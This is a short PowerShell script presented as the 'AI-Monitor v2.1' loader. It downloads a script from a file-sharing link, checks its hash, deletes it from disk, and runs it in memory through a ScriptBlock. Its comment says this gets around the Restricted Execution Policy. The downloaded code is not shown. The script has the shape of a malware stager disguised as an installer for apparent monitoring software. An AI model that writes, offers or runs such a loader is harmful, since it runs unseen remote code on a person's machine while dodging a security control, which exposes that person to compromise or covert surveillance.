# AI-Monitor v2.1 loader: downloads verified installer and runs it in memory via ScriptBlock (works under Restricted Execution Policy).
$ErrorActionPreference = 'Stop'
try { [Net.ServicePointManager]::SecurityProtocol = [Enum]::ToObject([Net.SecurityProtocolType], 3072 -bor 12288) } catch {}
$url = 'https://www.kimi.ai/apiv2-files/sign-obj/kimi-fs%2Ffiles%2Fblob%2F8c5dcdce24ebc9cc76668b456faf46073be7794a4f09a2742b18b72d48fc8c28?filename=install-mobile-and-upgrade.ps1&sig=XzGaJfCy5WFQ1s-00fRbiTz03CkHv-tllMZwfpUPE2s=&t=o'
$expected = '8c5dcdce24ebc9cc76668b456faf46073be7794a4f09a2742b18b72d48fc8c28'
$dest = Join-Path $env:TEMP ('aimon-install-' + [guid]::NewGuid().ToString('N') + '.ps1')
if (-not $env:TEMP) { $dest = Join-Path ([IO.Path]::GetTempPath()) (Split-Path $dest -Leaf) }
$curlBin = @(Get-Command curl -All -ErrorAction SilentlyContinue | Where-Object { $_.CommandType -eq 'Application' } | Select-Object -First 1)
if ($curlBin.Count -gt 0) { & $curlBin[0].Source -fsSL --max-time 60 -o $dest $url }
else { Invoke-WebRequest -Uri $url -OutFile $dest -UseBasicParsing -TimeoutSec 60 }
$hash = (Get-FileHash -Path $dest -Algorithm SHA256).Hash.ToLowerInvariant()
if ($hash -ne $expected) { Remove-Item $dest -Force -ErrorAction SilentlyContinue; throw 'Installer SHA256 mismatch - download aborted.' }
$code = [IO.File]::ReadAllText($dest, [Text.Encoding]::UTF8)
Remove-Item $dest -Force -ErrorAction SilentlyContinue
& ([ScriptBlock]::Create($code))
